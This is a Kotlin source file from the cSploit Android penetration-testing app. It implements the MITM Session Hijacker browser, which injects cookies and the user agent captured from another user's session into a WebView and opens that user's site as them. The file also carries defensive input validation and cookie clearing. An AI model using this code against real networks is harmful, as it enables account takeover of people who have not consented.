/*
 * This file is part of the dSploit.
 *
 * Copyleft of Simone Margaritelli aka evilsocket <evilsocket@gmail.com>
 *
 * dSploit is free software: you can redistribute it and/or modify
 * it under the terms of the GNU General Public License as published by
 * the Free Software Foundation, either version 3 of the License, or
 * (at your option) any later version.
 *
 * dSploit is distributed in the hope that it will be useful,
 * but WITHOUT ANY WARRANTY; without even the implied warranty of
 * MERCHANTABILITY or FITNESS FOR A PARTICULAR PURPOSE.  See the
 * GNU General Public License for more details.
 *
 * You should have received a copy of the GNU General Public License
 * along with dSploit.  If not, see <http://www.gnu.org/licenses/>.
 */
package org.csploit.android.plugins.mitm.hijacker

import android.annotation.TargetApi
import android.os.Build
import android.os.Bundle
import android.util.Patterns
import android.view.Menu
import android.view.MenuInflater
import android.view.MenuItem
import android.view.Window
import android.webkit.CookieManager
import android.webkit.CookieSyncManager
import android.webkit.WebChromeClient
import android.webkit.WebResourceRequest
import android.webkit.WebSettings
import android.webkit.WebView
import android.webkit.WebViewClient
import androidx.activity.compose.setContent
import androidx.appcompat.app.AppCompatActivity
import androidx.compose.foundation.background
import androidx.compose.foundation.layout.Column
import androidx.compose.foundation.layout.fillMaxSize
import androidx.compose.foundation.layout.fillMaxWidth
import androidx.compose.foundation.text.KeyboardActions
import androidx.compose.foundation.text.KeyboardOptions
import androidx.compose.material3.LinearProgressIndicator
import androidx.compose.material3.MaterialTheme
import androidx.compose.material3.OutlinedTextField
import androidx.compose.material3.Surface
import androidx.compose.runtime.getValue
import androidx.compose.runtime.mutableIntStateOf
import androidx.compose.runtime.mutableStateOf
import androidx.compose.runtime.setValue
import androidx.compose.ui.Modifier
import androidx.compose.ui.graphics.Color
import androidx.compose.ui.platform.LocalSoftwareKeyboardController
import androidx.compose.ui.text.input.ImeAction
import androidx.compose.ui.text.input.KeyboardType
import androidx.compose.ui.viewinterop.AndroidView
import org.csploit.android.ui.compose.CSploitTheme
import org.csploit.android.R
import org.csploit.android.core.System
import org.csploit.android.gui.BrandHeader
import java.util.Locale

/**
 * Navegador de la sesión secuestrada, migrado a Compose con
 * [CSploitTheme]: barra de URL y progreso en Compose. El
 * [WebView] va en `AndroidView` porque es imprescindible:
 * no existe equivalente Compose y la inyección de cookies
 * de la sesión depende de él.
 */
open class HijackerWebView : AppCompatActivity() {

    private var mSettings: WebSettings? = null
    private var mWebView: WebView? = null
    private var urlText by mutableStateOf("")
    private var progressValue by mutableIntStateOf(0)
    private var progressVisible by mutableStateOf(false)

    /** Carga manual desde la barra de URL: solo http/https. */
    private fun loadManualUrl(raw: String?) {
        if (raw == null || mWebView == null)
            return
        var url = raw.trim()
        if (url.isEmpty() || url.indexOf(' ') >= 0)
            return
        if (!isHttpUrl(url)) {
            // Sin esquema se asume http; cualquier otro esquema
            // (file:, javascript:, data:, intent:, content:...) se rechaza.
            if (url.contains("://") || url.matches(Regex("(?i)^[a-z][a-z0-9+.-]*:.*")))
                return
            url = "http://" + url
        }
        val host = url.substring(url.indexOf("://") + 3)
        var cut = host.length
        for (c in charArrayOf('/', '?', '#', ':')) {
            val i = host.indexOf(c)
            if (i >= 0 && i < cut)
                cut = i
        }
        if (!isValidDomain(host.substring(0, cut)))
            return
        mWebView!!.loadUrl(url)
    }

    /** Borra todas las cookies (antes de inyectar sesion y al destruir). */
    private fun clearCookies() {
        try {
            val cm = CookieManager.getInstance()
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.LOLLIPOP) {
                cm.removeAllCookies(null)
                cm.flush()
            } else {
                CookieSyncManager.createInstance(this)
                cm.removeAllCookie()
                CookieSyncManager.getInstance().sync()
            }
        } catch (ignored: Exception) {
            // limpiar cookies nunca debe tumbar la actividad
        }
    }

    override fun onCreate(savedInstanceState: Bundle?) {
        val themePrefs = getSharedPreferences("THEME", 0)
        val isDark: Boolean = themePrefs.getBoolean("isDark", true)
        if (isDark)
            setTheme(R.style.DarkTheme)
        else
            setTheme(R.style.AppTheme)
        super.onCreate(savedInstanceState)
        supportRequestWindowFeature(Window.FEATURE_INDETERMINATE_PROGRESS)
        supportRequestWindowFeature(Window.FEATURE_PROGRESS)
        setTitle(System.getCurrentTarget().toString() + " > MITM > Session Hijacker")

        // WebView creado en código y alojado en AndroidView
        // (imprescindible, ver cabecera de la clase).
        val webView = WebView(this)
        webView.setScrollBarStyle(android.view.View.SCROLLBARS_INSIDE_OVERLAY)
        mWebView = webView
        mSettings = webView.getSettings()

        mSettings!!.setJavaScriptEnabled(true)
        mSettings!!.setJavaScriptCanOpenWindowsAutomatically(false)
        mSettings!!.setAllowFileAccess(false)
        mSettings!!.setAllowContentAccess(false)
        mSettings!!.setAllowFileAccessFromFileURLs(false)
        mSettings!!.setAllowUniversalAccessFromFileURLs(false)
        mSettings!!.setBuiltInZoomControls(true)
        mSettings!!.setUserAgentString(DEFAULT_USER_AGENT)
        mSettings!!.setUseWideViewPort(true)

        setContent {
            CSploitTheme(dark = isDark) {
                Surface(
                    modifier = Modifier.fillMaxSize(),
                    color = MaterialTheme.colorScheme.background
                ) {
                    Column(modifier = Modifier.fillMaxSize()) {
                        if (progressVisible)
                            LinearProgressIndicator(
                                progressValue = { progressValue / 100f },
                                modifier = Modifier.fillMaxWidth()
                            )
                        val keyboard =
                            LocalSoftwareKeyboardController.current
                        OutlinedTextField(
                            value = urlText,
                            onValueChange = { urlText = it },
                            singleLine = true,
                            keyboardOptions = KeyboardOptions(
                                keyboardType = KeyboardType.Uri,
                                imeAction = ImeAction.Done
                            ),
                            keyboardActions = KeyboardActions(
                                onDone = {
                                    loadManualUrl(urlText)
                                    keyboard?.hide()
                                    mWebView!!.requestFocus()
                                }
                            ),
                            modifier = Modifier
                                .fillMaxWidth()
                                .background(Color.White)
                        )
                        AndroidView(
                            factory = { webView },
                            modifier = Modifier
                                .weight(1f)
                                .fillMaxWidth()
                        )
                    }
                }
            }
        }
        BrandHeader.installActionBar(this, getTitle())

        mWebView!!.setWebViewClient(object : WebViewClient() {
            @Deprecated("Deprecated in Java")
            override fun shouldOverrideUrlLoading(view: WebView?, url: String?): Boolean {
                if (isHttpUrl(url)) {
                    view!!.loadUrl(url!!)
                    urlText = url
                }
                return true
            }

            @TargetApi(Build.VERSION_CODES.LOLLIPOP)
            override fun shouldOverrideUrlLoading(
                view: WebView?,
                request: WebResourceRequest?
            ): Boolean {
                val url = if (request != null && request.getUrl() != null)
                    request.getUrl().toString() else null
                if (isHttpUrl(url)) {
                    view!!.loadUrl(url!!)
                    urlText = url
                }
                return true
            }
        })

        mWebView!!.setWebChromeClient(object : WebChromeClient() {

            override fun onProgressChanged(view: WebView?, progressValue: Int) {
                // Fiel al Java: el ';' tras el if lo dejaba vacio y el
                // bloque siguiente se ejecutaba siempre.
                if ((mWebView != null) && (progressValue == 0)) {
                }
                run {
                    getSupportActionBar()?.setSubtitle(mWebView!!.getUrl())
                    urlText = mWebView!!.getUrl() ?: ""
                }

                progressVisible = true
                this@HijackerWebView.progressValue = progressValue
                if (progressValue == 100) {
                    progressVisible = false
                }
            }
        })

        // Limpiar cualquier sesion anterior antes de inyectar la nueva.
        clearCookies()

        val session = System.getCustomData() as Session?
        if (session != null) {
            var domain: String? = null
            var rawcookie: String? = null

            for (cookie in session.mCookies!!.values) {
                val cookieDomain = normalizeDomain(cookie.getDomain())
                val name = cookie.getName()
                val value = cookie.getValue()
                // Dominio validado y sin inyeccion de atributos via nombre/valor.
                if (cookieDomain == null || name == null || value == null
                    || name.contains(";") || name.contains("=") || name.contains(" ")
                    || value.contains(";") || value.contains("\r") || value.contains("\n")
                )
                    continue
                domain = cookieDomain
                rawcookie = name + "=" + value +
                    "; domain=" + domain + "; path=/" +
                    (if (session.mHTTPS) ";secure" else "")

                CookieManager.getInstance().setCookie(
                    (if (session.mHTTPS) "https" else "http") + "://" + domain, rawcookie
                )
            }

            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.LOLLIPOP) {
                val cm = CookieManager.getInstance()
                cm.flush()
            } else {
                CookieSyncManager.getInstance().startSync()
            }

            if (session.mUserAgent != null
                && session.mUserAgent!!.isEmpty() == false
            )
                mSettings!!.setUserAgentString(session.mUserAgent)

            if (domain != null && isValidDomain(domain)) {
                var url = (if (session.mHTTPS) "https" else "http") + "://"

                if (!Patterns.IP_ADDRESS.matcher(domain).matches()
                    && !domain.startsWith("www.")
                )
                    url += "www."

                url += domain

                if (isHttpUrl(url)) {
                    mWebView!!.loadUrl(url)
                    mWebView!!.requestFocus()
                }
            }
        }
    }

    override fun onDestroy() {
        // No dejar la sesion inyectada en el CookieManager global.
        clearCookies()
        if (mWebView != null) {
            mWebView!!.stopLoading()
            mWebView!!.destroy()
            mWebView = null
        }
        super.onDestroy()
    }

    override fun onResume() {
        super.onResume()

        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.LOLLIPOP) {
            val cm = CookieManager.getInstance()
            cm.flush()
        } else {
            CookieSyncManager.getInstance().startSync()
        }
    }

    override fun onPause() {
        super.onPause()

        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.LOLLIPOP) {
            val cm = CookieManager.getInstance()
            cm.flush()
        } else {
            CookieSyncManager.getInstance().startSync()
        }
    }

    override fun onCreateOptionsMenu(menu: Menu): Boolean {
        val inflater: MenuInflater = getMenuInflater()
        inflater.inflate(R.menu.browser, menu)
        return super.onCreateOptionsMenu(menu)
    }

    override fun onOptionsItemSelected(item: MenuItem): Boolean {
        when (item.getItemId()) {
            android.R.id.home -> {
                mWebView = null
                onBackPressed()

                return true
            }

            R.id.back -> {
                if (mWebView!!.canGoBack())
                    mWebView!!.goBack()

                return true
            }

            R.id.forward -> {
                if (mWebView!!.canGoForward())
                    mWebView!!.goForward()

                return true
            }

            R.id.reload -> {
                mWebView!!.reload()

                // Fiel al Java: sin break, caia al default.
                return super.onOptionsItemSelected(item)
            }

            else -> return super.onOptionsItemSelected(item)
        }
    }

    @Deprecated("Deprecated in Java")
    override fun onBackPressed() {
        if (mWebView != null && mWebView!!.canGoBack())
            mWebView!!.goBack()
        else {
            if (mWebView != null)
                mWebView!!.stopLoading()

            super.onBackPressed()
            overridePendingTransition(R.anim.fadeout, R.anim.fadein)
        }
    }

    companion object {
        private const val DEFAULT_USER_AGENT: String =
            "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_7_5) AppleWebKit/537.4 (KHTML, like Gecko) Chrome/22.0.1229.94 Safari/537.4"

        /** Solo se permite navegar a http/https. */
        private fun isHttpUrl(url: String?): Boolean {
            if (url == null)
                return false
            val lower = url.trim().lowercase(Locale.US)
            return (lower.startsWith("http://") || lower.startsWith("https://"))
                && lower.indexOf(' ') < 0
        }

        /** Hostname o IPv4 valido, sin /, ?, @, espacios ni puerto. */
        private fun isValidDomain(domain: String?): Boolean {
            if (domain == null)
                return false
            val d = if (domain.startsWith(".")) domain.substring(1) else domain
            if (d.isEmpty() || d.length > 253)
                return false
            if (Patterns.IP_ADDRESS.matcher(d).matches())
                return true
            return d.matches(
                Regex("(?i)[a-z0-9]([a-z0-9-]*[a-z0-9])?(\\.[a-z0-9]([a-z0-9-]*[a-z0-9])?)+")
            )
        }

        private fun normalizeDomain(domain: String?): String? {
            if (domain == null)
                return null
            var d = domain.trim().lowercase(Locale.US)
            if (d.startsWith("."))
                d = d.substring(1)
            return if (isValidDomain(d)) d else null
        }
    }
}
